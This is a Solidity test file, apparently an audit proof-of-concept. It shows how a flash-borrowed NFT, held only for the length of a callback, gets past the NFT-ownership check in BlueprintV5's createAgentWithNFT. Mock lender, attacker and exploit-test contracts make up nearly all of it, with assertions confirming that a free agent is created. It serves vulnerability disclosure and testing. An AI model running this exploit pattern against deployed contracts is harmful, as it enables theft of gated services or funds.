// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract NFTLender_594_L05_r1 {
    MockERC721 public nft;

    constructor(MockERC721 _nft) {
        nft = _nft;
    }

    // flash-loan emulation: temporarily give tokenId to the borrower, run callback, take it back
    function flashLoan(uint256 tokenId, address target, bytes calldata data) external {
        nft.mint(msg.sender, tokenId); // lend: borrower now owns tokenId
        (bool ok,) = target.call(data);
        require(ok, "callback failed");
        nft.mint(address(this), tokenId); // return: lender owns tokenId again
    }
}

contract AttackerBorrower_594_L05_r1 {
    BlueprintV5 public bp;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function attack(address lender, uint256 tokenId, bytes32 pid) external {
        NFTLender_594_L05_r1(lender).flashLoan(
            tokenId, address(this), abi.encodeWithSelector(this.doCreate.selector, pid, tokenId)
        );
    }

    // called by the lender while we hold the borrowed NFT
    function doCreate(bytes32 pid, uint256 tokenId) external {
        bp.createAgentWithNFT(pid, "base64proposal", address(0), "https://server", tokenId);
    }
}

contract Exploit_594_L05_r1 is ExhibitHarness {
    MockERC721 mockNFT;
    NFTLender_594_L05_r1 lender;
    AttackerBorrower_594_L05_r1 atk;

    function _setup() private {
        mockNFT = new MockERC721();
        blueprint.setNFTContractAddress(address(mockNFT));

        // NFT collection held by a lending pool (real mint call)
        lender = new NFTLender_594_L05_r1(mockNFT);
        mockNFT.mint(address(lender), 42);

        atk = new AttackerBorrower_594_L05_r1(blueprint);
        _attacker(address(atk));
        _attacker(address(0xBAD));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        bytes32 pid = keccak256("fresh attacker project");
        bytes memory inner = abi.encodeWithSelector(AttackerBorrower_594_L05_r1.doCreate.selector, pid, 42);
        bytes memory data =
            abi.encodeWithSelector(NFTLender_594_L05_r1.flashLoan.selector, 42, address(atk), inner);

        // attacker never durably owns the NFT, yet creates a free agent via the borrowed token
        vm.prank(address(0xBAD));
        bool ok = _bypass("flashBorrowedNFTCreatesAgent", address(lender), data);
        assertTrue(ok, "bypass failed");

        // agent was created by an address that only held the NFT ephemerally
        bytes32 rid = blueprint.getLatestDeploymentRequestID(address(atk));
        assertTrue(rid != 0, "no deployment request created");
        (uint8 status,) = blueprint.requestDeploymentStatus(rid);
        assertTrue(status != 0, "request not registered");

        // NFT is back with the lender: attacker kept the free agent without owning the NFT
        assertEq(mockNFT.ownerOf(42), address(lender), "NFT not returned");
    }
}
